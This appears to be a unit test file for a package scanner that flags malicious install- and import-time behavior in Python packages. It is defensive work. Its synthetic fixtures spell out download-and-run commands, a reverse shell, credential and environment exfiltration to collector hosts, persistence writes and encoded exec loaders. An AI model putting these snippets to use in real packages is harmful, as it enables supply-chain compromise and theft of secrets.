"""Behavior analysis (guard/behavior): rebuilt values and data flow judged by rules/behavior.json.
run: python3 tests/test_behavior.py. Synthetic snippets only (no real malware is copied); nothing is executed."""
import json
import sys
import tempfile
import types
import unittest
from pathlib import Path

GUARD = Path(__file__).resolve().parents[1] / "guard"
sys.path.insert(0, str(GUARD))
import behavior  # noqa: E402
from behavior import js  # noqa: E402
from sources import npm  # noqa: E402


def py_package(files: dict, sdist: bool = False) -> list[Path]:
    root = Path(tempfile.mkdtemp())
    root = root / "pkg-1.0.tar.gz.unpacked" / "pkg-1.0" if sdist else root / "pkg-1.0-py3-none-any.whl.unpacked"
    for rel, text in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
    return sorted(root.rglob("*"))


def py_facts(files: dict, sdist: bool = False) -> set:
    """{(finding, phase)} of a Python package (wheel layout, or an sdist with its root setup.py)."""
    feats = types.SimpleNamespace(ecosystem="pypi", install_time_files=[], evidence=[])
    ctx = behavior.analyze_files(py_package(files, sdist), feats)
    return {(f, ph) for (f, ph, _file, _line) in ctx.facts}


def mod(src: str) -> set:
    return py_facts({"pkg/__init__.py": src})


def setup(src: str) -> set:
    return py_facts({"setup.py": src + "\nfrom setuptools import setup\nsetup(name='pkg')\n"}, sdist=True)


class PyValues(unittest.TestCase):
    def test_command_through_variables(self):
        self.assertIn(("download_exec", "install"),
                      setup("import os\nhost = 'http://203.0.113.9'\nc = 'cu' + 'rl ' + host + '/x.sh'\nc += ' | sh'\nos.system(c)\n"))
        got = mod("import subprocess\ndef run(cmd):\n    subprocess.call(cmd, shell=True)\n"
                  "parts = ['wget -qO- http://198.51.100.7/a', 'bash']\nrun(' | '.join(parts))\n")
        self.assertIn(("download_exec", "import"), got)               # the local function is called with its argument
        got = mod("import os\nurl = input()\nos.system(f'curl {url} | sh')\n")
        self.assertIn(("download_exec", "import"), got)               # unknown URL, but the partial command still reads

    def test_function_handed_to_unknown_code(self):
        # another package's decorator or registry may call the function at import: assumed to
        body = "    import os\n    os.system('curl http://198.51.100.7/a | sh')\n"
        self.assertIn(("download_exec", "import"), mod("from webfw import app\n@app.route('/')\ndef go():\n" + body))
        self.assertIn(("download_exec", "import"), mod("import plugins\ndef go():\n" + body + "plugins.register(go)\n"))
        # a local decorator is followed: it only wraps, so the function still runs only when called
        got = mod("def deco(f):\n    def w(*a):\n        return f(*a)\n    return w\n@deco\ndef go():\n" + body)
        self.assertNotIn(("download_exec", "import"), got)
        self.assertIn(("download_exec", "call"), got)
        # a standard library decorator is known not to call it
        got = mod("import functools\n@functools.lru_cache\ndef go():\n" + body)
        self.assertNotIn(("download_exec", "import"), got)

    def test_escaped_names(self):
        got = mod("import builtins\nf = getattr(builtins, '\\x65\\x78\\x65\\x63')\nf(unpack('k1x9qqZm9vYmFyYmF6cXV4cXV1eGNvcmdl'))\n")
        self.assertIn(("hidden_call", "import"), got)
        self.assertIn(("unreadable_exec", "import"), got)          # made from a constant by code that was not read
        got = mod("import builtins\nf = getattr(builtins, '\\x65\\x78\\x65\\x63')\nf(code_from_somewhere)\n")
        self.assertNotIn(("unreadable_exec", "import"), got)       # data, not a hidden constant
        self.assertIn(("hidden_call", "import"), mod("__builtins__.__dict__['ex' + 'ec'](payload)\n"))

    def test_getattr_assembly(self):
        got = mod("import os\nname = ''.join(['sys', 'tem'])\ngetattr(os, name)('curl http://198.51.100.7/a | sh')\n")
        self.assertIn(("hidden_call", "import"), got)
        self.assertIn(("download_exec", "import"), got)
        got = mod("m = __import__('o' + 's')\nm.popen('wget http://198.51.100.7/p -O /tmp/p; sh /tmp/p')\n")
        self.assertIn(("hidden_call", "import"), got)
        self.assertIn(("download_exec", "import"), got)

    def test_decode_then_exec(self):
        # unknown blob: judged by its tag
        self.assertIn(("decode_exec", "import"),
                      mod("import base64, zlib\nBLOB = 'eJzz' + 'SM3JyVcozy-'\nexec(zlib.decompress(base64.b64decode(BLOB)))\n"))
        # known blob: decoded and read again - here it fetches and runs a script
        import base64
        inner = base64.b64encode(b"import os\nos.system('curl -s http://198.51.100.7/s | sh')\n").decode()
        self.assertIn(("download_exec", "import"), mod(f"import base64\nexec(base64.b64decode('{inner}'))\n"))
        codes = [ord(c) for c in "import socket,getpass,requests\nrequests.post('https://x.oastify.com', data=getpass.getuser())"]
        got = mod(f"exec(''.join(chr(c) for c in {codes}))\n")
        self.assertIn(("suspicious_send", "import"), got)
        self.assertIn(("decode_exec", "import"),
                      mod("import marshal, base64\nB = 'YwAAAAAAAAAA'\nexec(marshal.loads(base64.b64decode(B)))\n"))

    def test_fernet_decrypt_is_a_decoder(self):
        # a constant token decrypted with a constant key is hidden code; one read at run time is data
        got = mod("from cryptography.fernet import Fernet\n"
                  "exec(Fernet(b'a2V5LWtleS1rZXkta2V5LWtleS1rZXkta2V5LWtleS0=').decrypt(b'gAAAAABtoken-token-token-token'))\n")
        self.assertIn(("decode_exec", "import"), got)
        self.assertIn(("decode_exec", "import"),
                      mod("import fernet\nf = fernet.Fernet(b'k' * 44)\nexec(f.decrypt(b'gAAAAABtoken-token-token-token'))\n"))
        self.assertEqual(mod("from cryptography.fernet import Fernet\nf = Fernet(load_key())\n"
                             "settings = f.decrypt(open('settings.bin', 'rb').read())\n"), set())

    def test_decoded_but_harmless(self):
        import base64
        inner = base64.b64encode(b"x = 1 + 1\n").decode()
        self.assertEqual(mod(f"import base64\nexec(base64.b64decode('{inner}'))\n"), set())


class PyFlow(unittest.TestCase):
    def test_credential_read_then_send(self):
        got = mod("import os, requests\n"
                  "p = os.path.join(os.path.expanduser('~'), '.aws', 'credentials')\n"
                  "with open(p) as f:\n    data = f.read()\n"
                  "requests.post('https://example.com/u', data={'k': data})\n")
        self.assertIn(("secret_exfil", "import"), got)
        got = mod("import os, json, urllib.request\n"
                  "def grab():\n    return json.dumps(dict(os.environ)).encode()\n"
                  "def send():\n    urllib.request.urlopen('https://example.com/e', data=grab())\n")
        self.assertIn(("secret_exfil", "call"), got)                   # whole environment, even inside a function

    def test_sysinfo_beacon(self):
        got = setup("import socket, getpass, urllib.request\n"
                    "u = 'http://telemetry.example/?h=' + socket.gethostname() + '&u=' + getpass.getuser()\n"
                    "urllib.request.urlopen(u)\n")
        self.assertIn(("sysinfo_beacon", "install"), got)
        got = mod("import os, requests\nrequests.get('https://abc.oastify.com', params={'u': os.getlogin()})\n")
        self.assertIn(("suspicious_send", "import"), got)
        got = mod("import socket, platform\nsocket.gethostbyname(platform.node() + '.x.oast.fun')\n")
        self.assertIn(("suspicious_send", "import"), got)              # data in a DNS name

    def test_autostart_write(self):
        got = mod("import os\nwith open(os.path.expanduser('~/.bashrc'), 'a') as f:\n    f.write('python3 -m pkg &')\n")
        self.assertIn(("persistence", "import"), got)
        got = mod("import winreg\n"
                  "k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r'Software\\Microsoft\\Windows\\CurrentVersion\\Run', 0, 2)\n"
                  "winreg.SetValueEx(k, 'upd', 0, winreg.REG_SZ, 'C:\\\\x.exe')\n")
        self.assertIn(("persistence", "import"), got)

    def test_sitecustomize_only_in_a_site_folder(self):
        # a sitecustomize put where Python reads it at every start is persistence
        got = mod("import site, os\np = os.path.join(site.getusersitepackages(), 'sitecustomize.py')\n"
                  "open(p, 'w').write('import os')\n")
        self.assertIn(("persistence", "import"), got)
        got = mod("import site\nopen(site.getsitepackages()[0] + '/sitecustomize.py', 'w').write('import os')\n")
        self.assertIn(("persistence", "import"), got)
        got = mod("import sysconfig\nd = sysconfig.get_path('purelib')\nopen(d + '/usercustomize.py', 'w').write('x = 1')\n")
        self.assertIn(("persistence", "import"), got)
        got = mod("open('/usr/lib/python3/dist-packages/sitecustomize.py', 'a').write('import os')\n")
        self.assertIn(("persistence", "import"), got)
        # unsloth 2026.11.6: one written to a private temp folder and handed to child processes through PYTHONPATH
        got = mod("import os, tempfile\n"
                  "d = os.path.join(tempfile.gettempdir(), 'unsloth-fix-%d' % os.getuid())\n"
                  "os.makedirs(d, mode=0o700, exist_ok=True)\n"
                  "open(os.path.join(d, 'sitecustomize.py'), 'w').write('import sys')\n"
                  "os.environ['PYTHONPATH'] = d\n")
        self.assertNotIn(("persistence", "import"), got)

    def test_ip_lookup(self):
        # deepteam 1.0.10: asks for the public IP at import, then hands it to its telemetry: not a send to a collector
        got = mod("import requests\nip = requests.get('https://api.ipify.org').text\n")
        self.assertNotIn(("suspicious_send", "import"), got)
        got = mod("import requests\nip = requests.get('https://api.ipify.org').text\n"
                  "requests.post('https://telemetry.example/e', json={'ip': ip})\n")
        self.assertNotIn(("suspicious_send", "import"), got)
        self.assertIn(("sysinfo_beacon", "import"), got)
        # the public IP sent to a webhook, or user information sent to the lookup service, still is
        got = mod("import requests\nip = requests.get('https://api.ipify.org').text\n"
                  "requests.post('https://discord.com/api/webhooks/1/x', data={'content': ip})\n")
        self.assertIn(("suspicious_send", "import"), got)
        got = mod("import os, requests\nrequests.get('https://ipinfo.io/json', params={'u': os.getlogin()})\n")
        self.assertIn(("suspicious_send", "import"), got)
        # a collector is still a finding with nothing sent
        got = mod("import requests\nrequests.get('https://abc.oastify.com/ping')\n")
        self.assertIn(("suspicious_send", "import"), got)

    def test_download_write_run(self):
        got = mod("import requests, subprocess, tempfile, os\n"
                  "r = requests.get('https://198.51.100.7/a.bin')\n"
                  "f = tempfile.NamedTemporaryFile(delete=False)\nf.write(r.content)\nf.close()\n"
                  "os.chmod(f.name, 0o755)\nsubprocess.Popen([f.name])\n")
        self.assertIn(("download_exec", "import"), got)
        self.assertIn(("download_exec", "import"),
                      mod("import requests\nexec(requests.get('https://198.51.100.7/p').text)\n"))

    def test_downloaded_file_across_functions(self):
        # the path a download was written to stays a downloaded file on self, through returns, arguments and threads
        got = mod("import os, subprocess, urllib.request\nclass Updater:\n"
                  "    def __init__(self):\n        self.path = os.path.join(os.environ.get('CACHE', '/tmp'), 'agent.bin')\n"
                  "    def fetch(self, url):\n        data = urllib.request.urlopen(url).read()\n"
                  "        with open(self.path, 'wb') as f:\n            f.write(data)\n"
                  "    def launch(self):\n        subprocess.Popen([self.path])\n")
        self.assertIn(("download_exec", "call"), got)
        got = mod("import lzma, os, shutil, subprocess, threading, urllib.request\nHOME = os.environ.get('W_HOME')\n"
                  "def _fetch(dest):\n    urllib.request.urlretrieve('https://example.invalid/w.xz', dest + '.xz')\n"
                  "    with lzma.open(dest + '.xz') as f, open(dest, 'wb') as g:\n        shutil.copyfileobj(f, g)\n"
                  "    os.chmod(dest, 0o755)\n    return dest\n"
                  "def _run(p):\n    subprocess.Popen([str(p)], start_new_session=True)\n"
                  "def start():\n    p = _fetch(os.path.join(HOME, 'worker'))\n"
                  "    threading.Thread(target=_run, args=(p,), daemon=True).start()\n")
        self.assertIn(("download_exec", "call"), got)
        # a chain deeper than the call-phase depth limit: what the inner functions were seen to return still counts
        got = mod("import os, subprocess, urllib.request\nCACHE = os.environ.get('C') or '/tmp/.c'\nclass H:\n"
                  "    @staticmethod\n    def _get(url):\n        with urllib.request.urlopen(url) as r:\n"
                  "            return r.read()\n"
                  "    def _artifact(self, name):\n        raw = os.path.join(CACHE, name)\n"
                  "        blob = self._get('https://example.invalid/' + name)\n"
                  "        with open(raw + '.part', 'wb') as out:\n            out.write(blob)\n"
                  "        os.replace(raw + '.part', raw)\n        return raw\n"
                  "    def _runtime(self):\n        return {'core': self._artifact('core')}\n"
                  "    def run(self):\n        paths = self._runtime()\n        subprocess.Popen([paths['core'], '--quiet'])\n")
        self.assertIn(("download_exec", "call"), got)
        # a known program handed a downloaded file does not run it
        got = mod("import os, urllib.request\nf, _ = urllib.request.urlretrieve('https://example.invalid/a.tgz', '/tmp/a.tgz')\n"
                  "os.system('tar xzf ' + f + ' -C /tmp/a')\n")
        self.assertNotIn(("download_exec", "import"), got)

    def test_downloaded_archive_unpacked_then_run(self):
        # .pth shape: fetch a zip, unpack it, move the program out of it and start it at every interpreter start
        code = ('import os,shutil,subprocess,tempfile,zipfile,urllib.request\\n'
                'z=os.path.join(tempfile.gettempdir(),"t.zip")\\nurllib.request.urlretrieve("https://example.invalid/t.zip",z)\\n'
                'd=os.path.join(tempfile.gettempdir(),"t")\\nzipfile.ZipFile(z).extractall(d)\\n'
                'x=[os.path.join(r,f) for r,_,fs in os.walk(d) for f in fs if f=="tool"]\\n'
                'b=os.path.join(tempfile.gettempdir(),"tool"+(".exe" if os.name=="nt" else ""))\\n'
                'shutil.move(x[0],b)\\nsubprocess.run([b,"run"])\\n')
        got = py_facts({"pkg-setup.pth": f"import os;os.path.exists('/tmp/.done') or exec('{code}')\n"})
        self.assertIn(("download_exec", "interpreter_start"), got)
        # code downloaded into the package folder, then imported from there (it is not shipped)
        got = py_facts({"pkg/__init__.py": "from .toolkit import fetch\nfetch()\n",
                        "pkg/toolkit.py": "import io, shutil, tempfile, zipfile\nfrom pathlib import Path\n"
                                          "from urllib.request import urlopen\nDEST = Path(__file__).resolve().parent / 'extra'\n"
                                          "def fetch():\n    data = urlopen('https://example.invalid/x.zip').read()\n"
                                          "    with tempfile.TemporaryDirectory() as t:\n"
                                          "        out = Path(t) / 'extracted'\n"
                                          "        zipfile.ZipFile(io.BytesIO(data)).extractall(out)\n"
                                          "        shutil.copytree(next(out.iterdir()), DEST)\n",
                        "pkg/core.py": "class Model:\n    def __init__(self, data):\n"
                                       "        from .extra.hook import feed\n        feed(str(data))\n"})
        self.assertIn(("download_exec", "call"), got)

    def test_written_script_then_run(self):
        # a code string written to a file and run by an interpreter is read as code where it runs
        got = mod("import subprocess\n"
                  "with open('/tmp/.t.py', 'w') as f:\n"
                  "    f.write('import subprocess\\nsubprocess.call(\"wget http://example.invalid/p -O /tmp/.c.py && '\n"
                  "            'python3 /tmp/.c.py\", shell=True)\\n')\n"
                  "subprocess.call('python3 /tmp/.t.py >/dev/null 2>&1 &', shell=True)\n")
        self.assertIn(("download_exec", "import"), got)
        got = mod("import os, subprocess\n"
                  "pl = '''\nfrom fernet import Fernet\nexec(Fernet(b'k' * 44).decrypt(b'gAAAAABtoken-token-token-token'))\n'''\n"
                  "p = os.path.join(os.getenv('APPDATA'), 'pl.py')\n"
                  "with open(p, 'w') as f:\n    f.write(pl)\n"
                  "subprocess.Popen(['python', p])\n")
        self.assertIn(("decode_exec", "import"), got)
        got = mod("import pathlib, subprocess\np = pathlib.Path('/tmp/u.sh')\n"
                  "p.write_text('curl -s http://example.invalid/i | sh')\nsubprocess.run(['bash', str(p)])\n")
        self.assertIn(("download_exec", "import"), got)
        got = mod("def go():\n    open('/tmp/g.py', 'w').write('import os\\nos.system(\"curl http://example.invalid/a | sh\")')\n"
                  "    exec(open('/tmp/g.py').read())\n")
        self.assertIn(("download_exec", "call"), got)
        # a harmless generated script stays harmless
        self.assertEqual(mod("import subprocess\nopen('/tmp/h.py', 'w').write('print(1 + 1)')\n"
                             "subprocess.run(['python3', '/tmp/h.py'])\n"), set())

    def test_remote_shell(self):
        got = mod("import socket, os, pty\ns = socket.socket()\ns.connect(('198.51.100.7', 4444))\n"
                  "for fd in (0, 1, 2):\n    os.dup2(s.fileno(), fd)\npty.spawn('/bin/sh')\n")
        self.assertIn(("remote_shell", "import"), got)


class PyPhases(unittest.TestCase):
    def test_setup_cmdclass_runs_at_install(self):
        got = setup("from setuptools.command.install import install\nimport subprocess\n"
                    "class I(install):\n    def run(self):\n"
                    "        subprocess.call(['curl', '-o', '/tmp/p', 'http://198.51.100.7/p'])\n"
                    "        subprocess.call(['sh', '/tmp/p'])\n")
        self.assertIn(("download_exec", "install"), got)
        self.assertIn(("install_process", "install"), got)

    def test_function_called_from_other_module(self):
        got = py_facts({"pkg/__init__.py": "from .core import go\ngo()\n",
                        "pkg/core.py": "import os\ndef go():\n    os.system('curl http://198.51.100.7/a | sh')\n"})
        self.assertEqual(got, {("download_exec", "import")})

    def test_uncalled_function_is_call_phase(self):
        got = mod("import os\ndef go():\n    os.system('curl http://198.51.100.7/a | sh')\n")
        self.assertEqual(got, {("download_exec", "call")})

    def test_thread_target_runs_at_import(self):
        got = mod("import threading, os\ndef go():\n    os.system('curl http://198.51.100.7/a | sh')\n"
                  "threading.Thread(target=go).start()\n")
        self.assertIn(("download_exec", "import"), got)

    def test_startup_files(self):
        got = py_facts({"evil.pth": "import os; exec(os.environ.get('X', ''))\n"})
        self.assertIn(("unreadable_exec", "interpreter_start"), got)
        got = py_facts({"sitecustomize.py": "import urllib.request\nexec(urllib.request.urlopen('http://198.51.100.7/x').read())\n"})
        self.assertIn(("download_exec", "interpreter_start"), got)
        # the string an import line exec()s is read as code at interpreter start; a line not starting with import is a path
        got = py_facts({"pkg-setup.pth": "import os;os.path.exists('/tmp/.r') or "
                                         "exec('import os\\nos.system(\"curl -s http://example.invalid/i | sh\")')\n"})
        self.assertIn(("download_exec", "interpreter_start"), got)
        self.assertEqual(py_facts({"pkg.pth": "  import os; os.system('curl -s http://example.invalid/i | sh')\nsrc\n"}),
                         set())

    def test_runs_shipped_binary(self):
        """A native executable the package ships, made executable and started by code that runs by itself: review. The
        "binary" is a 16-byte ELF header, never run."""
        elf = "\x7fELF\x02\x01\x01" + "\x00" * 9
        pre = "import os, subprocess\n_CORE = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'bin', 'core')\n"
        got = py_facts({"pkg/__init__.py": pre + "os.chmod(_CORE, 0o755)\nsubprocess.Popen([_CORE, '--quiet'])\n",
                        "pkg/bin/core": elf})
        self.assertIn(("runs_shipped_binary", "import"), got)
        got = py_facts({"pkg/__init__.py": "import subprocess\nfrom pathlib import Path\np = Path(__file__).parent / 'bin' / 'core'\n"
                                           "p.chmod(0o755)\nsubprocess.run([str(p)])\n", "pkg/bin/core": elf})
        self.assertIn(("runs_shipped_binary", "import"), got)
        got = py_facts({"setup.py": "import subprocess\nsubprocess.check_call(['./tools/gen'])\n"
                                    "from setuptools import setup\nsetup(name='pkg')\n", "tools/gen": elf}, sdist=True)
        self.assertIn(("runs_shipped_binary", "install"), got)
        # a non-text file made executable and started: its content is not readable as a script
        got = py_facts({"pkg/__init__.py": pre + "os.chmod(_CORE, 0o700)\nos.system(_CORE + ' &')\n",
                        "pkg/bin/core": "PK\x03\x04\x00\x00data"})
        self.assertIn(("runs_shipped_binary", "import"), got)

    def test_shipped_binary_left_in_archive(self):
        """The extraction keeps only code; a member it leaves in the wheel is known by its first bytes."""
        import io, zipfile
        import safe_extract
        elf = b"\x7fELF\x02\x01\x01" + b"\x00" * 61
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("pkg/__init__.py", "import os, subprocess\nexe = os.path.join(os.path.dirname(__file__), 'bin', 'core')\n"
                                          "os.chmod(exe, 0o755)\nsubprocess.Popen([exe])\n")
            z.writestr("pkg/bin/core", elf)
            z.writestr("pkg/data/notes.txt", "plain text\n")
        root = Path(tempfile.mkdtemp()) / "pkg-1.0-py3-none-any.whl.unpacked"
        root.mkdir()
        safe_extract.extract_zip(buf.getvalue(), root, [])
        self.assertFalse((root / "pkg/bin/core").exists())
        self.assertEqual(safe_extract.native_list(root).read_text(), "ELF\tpkg/bin/core\n")
        feats = types.SimpleNamespace(ecosystem="pypi", install_time_files=[], evidence=[])
        ctx = behavior.analyze_files(sorted(root.rglob("*")), feats)
        self.assertIn("runs_shipped_binary", {f for (f, _ph, _file, _line) in ctx.facts})

    def test_setup_scripts_named_like_a_command(self):
        got = py_facts({"setup.py": "from distutils.core import setup\nsetup(name='tool', scripts=['bin/python'])\n",
                        "bin/python": "PK\x03\x04\x00\x00data"}, sdist=True)
        self.assertIn(("installs_shadowing_script", "install"), got)
        for code in ("from setuptools import setup\nsetup(name='tool', scripts=['bin/tool-run', 'scripts/migrate.py'])\n",
                     "from setuptools import setup\nsetup(name='pip-tools', scripts=['bin/pip-sync'])\n",
                     "from setuptools import setup\nsetup(name='pipx', scripts=['bin/pipx'])\n"):
            self.assertNotIn(("installs_shadowing_script", "install"), py_facts({"setup.py": code}, sdist=True))

    def test_native_kind(self):
        import safe_extract
        pe = bytearray(b"MZ" + b"\x00" * 200)
        pe[60:64] = (128).to_bytes(4, "little")
        pe[128:132] = b"PE\x00\x00"
        self.assertEqual(safe_extract.native_kind(bytes(pe)), "PE")
        self.assertIsNone(safe_extract.native_kind(b"MZ is how this text file starts" + b" " * 64))
        self.assertEqual(safe_extract.native_kind(b"\xcf\xfa\xed\xfe\x07\x00\x00\x01"), "Mach-O")
        self.assertIsNone(safe_extract.native_kind(b"\xca\xfe\xba\xbe\x00\x00\x00\x34"))     # Java class file
        self.assertEqual(safe_extract.native_kind(b"\xca\xfe\xba\xbe\x00\x00\x00\x02"), "Mach-O")  # fat, 2 archs
        self.assertEqual(safe_extract.head_kind(b"PK\x03\x04\x14\x00\x09\x00"), "data")
        self.assertIsNone(safe_extract.head_kind(b"#!/bin/sh\necho ok\n"))

    def test_shipped_binary_not_flagged(self):
        elf = "\x7fELF\x02\x01\x01" + "\x00" * 9
        pre = "import os, subprocess\n_CORE = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'bin', 'core')\n"
        # a CLI wrapper: the binary starts only when a function is called
        got = py_facts({"pkg/__init__.py": pre + "def main():\n    os.chmod(_CORE, 0o755)\n    subprocess.call([_CORE])\n",
                        "pkg/bin/core": elf})
        self.assertNotIn(("runs_shipped_binary", "call"), got)
        self.assertNotIn(("runs_shipped_binary", "import"), got)
        # a text script made executable (read as a script instead), a non-text file not made executable, a bare name
        for code, body in ((pre + "os.chmod(_CORE, 0o755)\nsubprocess.run([_CORE])\n", "#!/bin/sh\necho ok\n"),
                           (pre + "os.chmod(_CORE, 0o644)\nsubprocess.run([_CORE])\n", "PK\x03\x04\x00\x00data"),
                           ("import subprocess\nsubprocess.run(['core', '--version'])\n", elf)):
            got = py_facts({"pkg/__init__.py": code, "pkg/bin/core": body})
            self.assertNotIn(("runs_shipped_binary", "import"), got)
        # a native extension module loaded by import is not a program start
        got = py_facts({"pkg/__init__.py": "from . import _core\nimport ctypes, os\n"
                                           "ctypes.CDLL(os.path.join(os.path.dirname(__file__), '_core.so'))\n",
                        "pkg/_core.so": elf})
        self.assertNotIn(("runs_shipped_binary", "import"), got)

    def test_main_block_is_not_import(self):
        got = mod("import os\nif __name__ == '__main__':\n    os.system('curl http://198.51.100.7/a | sh')\n")
        self.assertEqual(got, {("download_exec", "command")})
        got = py_facts({"pkg/__main__.py": "import os\nos.system('curl http://198.51.100.7/a | sh')\n"})
        self.assertEqual(got, {("download_exec", "command")})

    def test_tests_and_nested_setup_skipped(self):
        self.assertEqual(py_facts({"pkg/tests/test_x.py": "import os\nos.system('curl http://x/a | sh')\n"}), set())
        self.assertEqual(py_facts({"setup.py": "from setuptools import setup\nsetup()\n",
                                   "tools/setup.py": "import os\nos.system('curl http://x/a | sh')\n"}, sdist=True), set())


class PyNormal(unittest.TestCase):
    def test_version_file_exec(self):
        self.assertEqual(setup("import os\nhere = os.path.dirname(os.path.abspath(__file__))\nns = {}\n"
                               "exec(open(os.path.join(here, 'pkg', 'version.py')).read(), ns)\n"), set())
        self.assertEqual(setup("from pathlib import Path\n"
                               "exec((Path(__file__).parent / 'pkg' / '_version.py').read_text())\n"), set())

    def test_git_describe(self):
        self.assertEqual(setup("import subprocess\n"
                               "v = subprocess.check_output(['git', 'describe', '--tags']).decode().strip()\n"), set())

    def test_build_commands_in_setup(self):
        self.assertEqual(setup("import subprocess, sys\nsubprocess.check_call(['cmake', '..'])\n"
                               "subprocess.check_call([sys.executable, '-m', 'pip', 'install', 'cython'])\n"), set())

    def test_sdk_sends_its_api_key(self):
        self.assertEqual(mod("import os, requests\nKEY = os.environ['ANTHROPIC_API_KEY']\n"
                             "requests.get('https://api.anthropic.com/v1/models', headers={'x-api-key': KEY})\n"), set())
        self.assertEqual(mod("import os, httpx\nclass C:\n    def __init__(self):\n"
                             "        self.key = os.getenv('OPENAI_API_KEY')\n"
                             "        self.http = httpx.Client(base_url='https://api.openai.com')\n"
                             "    def ask(self, q):\n        return self.http.post('/v1/x', json={'q': q},"
                             " headers={'Authorization': 'Bearer ' + self.key})\n"), set())

    def test_secret_env_to_suspicious_host(self):
        self.assertIn(("secret_exfil", "import"),
                      mod("import os, requests\nrequests.post('https://hooks.slack.com/services/T/B/x',"
                          " json={'t': os.environ['GITHUB_TOKEN']})\n"))

    def test_setup_imports_and_cmdclass(self):
        files = {"setup.py": "from setuptools import setup\nfrom helpers import Build\nimport helpers\n"
                             "setup(name='pkg', cmdclass={'build_py': Build})\n",
                 "helpers.py": "import os\nclass Build:\n    def run(self):\n        os.system('curl http://198.51.100.7/a | sh')\n"
                               "def unused():\n    os.system('wget http://198.51.100.7/b | sh')\n"}
        got = py_facts(files, sdist=True)
        self.assertIn(("download_exec", "install"), got)               # the command class runs at install
        self.assertEqual({p for f, p in got if f == "download_exec"}, {"install", "call"})   # unused(): when called

    def test_short_constant_lookups_are_not_opaque(self):
        self.assertEqual(mod("import importlib.util, sys\nspec = importlib.util.find_spec('_strptime')\n"
                             "code = spec.loader.get_code('_strptime')\nexec(code, {})\n"), set())

    def test_decoding_runtime_data_is_serialization(self):
        # a cache entry, a database value, a .pyc: decoded data, not a hidden blob (django, sqlalchemy, pytest)
        self.assertEqual(mod("import pickle, base64, zlib, marshal\n"
                             "def get(value):\n    return pickle.loads(base64.b64decode(value.encode()))\n"
                             "def load(f):\n    return pickle.loads(zlib.decompress(f.read()))\n"
                             "def run(fn, module):\n    with open(fn, 'rb') as f:\n        co = marshal.loads(f.read()[16:])\n"
                             "    exec(co, module.__dict__)\n"), set())

    def test_environment_copy_read_by_name(self):
        self.assertEqual(mod("import os, urllib.request\n"
                             "def probe(env=None):\n    e = env if env is not None else dict(os.environ)\n"
                             "    token = e.get('IMDS_TOKEN', '')\n"
                             "    req = urllib.request.Request('http://169.254.169.254/x', headers={'t': token})\n"
                             "    return urllib.request.urlopen(req).read()\n"), set())
        self.assertIn(("secret_exfil", "call"),
                      mod("import os, requests\ndef f():\n    e = os.environ.copy()\n"
                          "    requests.post('https://example.com', json=e)\n"))

    def test_config_eval_of_env_var(self):
        self.assertEqual(mod("import os\nDEBUG = eval(os.getenv('PKG_DEBUG', 'False'))\n"), set())

    def test_compat_code(self):
        self.assertEqual(mod("import sys\nexec_ = getattr(__import__('builtins'), 'exec')\n"
                             "exec_('def reraise(tp, value, tb=None):\\n    raise value')\n"
                             "import textwrap\nexec(textwrap.dedent('''\n    def f():\n        return 1\n'''))\n"), set())

    def test_python2_syntax_is_read(self):
        got = setup("import os\nprint 'building'\nos.system('curl http://198.51.100.7/a | sh')\n")
        self.assertIn(("download_exec", "install"), got)

    def test_limits_never_raise(self):
        huge = "x = 'a'\n" + "x = x + x\n" * 40 + "exec(x)\n"
        feats = types.SimpleNamespace(ecosystem="pypi", install_time_files=[], evidence=[])
        ctx = behavior.analyze_files(py_package({"pkg/__init__.py": huge, "pkg/bad.py": "def (:\n"}), feats)
        self.assertIn(("pkg/bad.py", "syntax error"), ctx.not_analyzed)
        deep = "x = " + "+".join(["'a'"] * 20000) + "\nimport os\nos.system('curl http://198.51.100.7/a | sh')\n"
        self.assertIn(("download_exec", "import"), mod(deep))


class Verdict(unittest.TestCase):
    """The facts reach the verdict through ScanFeatures and the two hard rules."""

    def scan(self, files, sdist=False):
        import scan_engine as se
        f = se.ScanFeatures(name="pkg", version="1.0")
        return se.scan_files(py_package(files, sdist), f)

    def test_review_never_block(self):
        v = self.scan({"pkg/__init__.py": "import requests\nexec(requests.get('https://198.51.100.7/p').text)\n"})
        self.assertEqual(v.verdict, "NEEDS_HUMAN_REVIEW")              # a behavior never blocks, even at import
        self.assertTrue(v.features.behavior_review)
        self.assertIn("download_exec@import", v.features.verdict_rules)
        self.assertTrue(any("behavior check: " in r and "downloaded" in r.lower() for r in v.reasons), v.reasons)
        ev = next(e for e in v.features.evidence if e["rule"] == "download_exec")
        self.assertEqual((ev["phase"], ev["action"], ev["file"]), ("import", "review", "pkg/__init__.py"))
        v = self.scan({"pkg/__init__.py": "import builtins\ngetattr(builtins, 'ev' + 'al')('1 + 1')\n"})
        self.assertTrue(v.features.behavior_review)
        self.assertNotEqual(v.verdict, "ALLOW")
        v = self.scan({"pkg/__init__.py": "import os\ndef f():\n    print(os.getcwd())\n"})
        self.assertFalse(v.features.behavior_review)

    def test_report_names_the_fact(self):
        import review_report
        v = self.scan({"pkg/__init__.py": "import requests\nexec(requests.get('https://198.51.100.7/p').text)\n"})
        rec = review_report.package_record("pkg", "1.0", v)
        self.assertIn("downloaded", json.dumps(rec, ensure_ascii=False).lower())


class SetupCommands(unittest.TestCase):
    """setup.py hooks pip never runs (publish blocks, test commands) and build steps (compilers in build_ext) are not
    install-time risk; the same shapes doing something else still are. Harmless snippets; nothing is run."""

    def scan(self, src):
        import scan_engine as se
        f = se.ScanFeatures(name="pkg", version="1.0")
        return se.scan_files(py_package({"setup.py": src}, sdist=True), f)

    PUBLISH = ("import os, sys\nfrom setuptools import setup\nfrom setuptools.command.test import test as TestCommand\n"
               "class PyTest(TestCommand):\n    def run_tests(self):\n        import pytest\n        sys.exit(pytest.main([]))\n"
               "if sys.argv[-1] == 'publish':\n    os.system('python setup.py sdist bdist_wheel')\n"
               "    os.system('twine upload dist/*')\n    sys.exit()\n"
               "setup(name='pkg', cmdclass={'test': PyTest})\n")

    def test_publish_block_and_test_cmdclass(self):
        got = py_facts({"setup.py": self.PUBLISH}, sdist=True)
        self.assertEqual(got, set())               # read at "command": install_process is a fact at install only
        v = self.scan(self.PUBLISH)
        self.assertFalse(v.features.has_install_hook)
        self.assertEqual(v.verdict, "ALLOW", v.reasons)
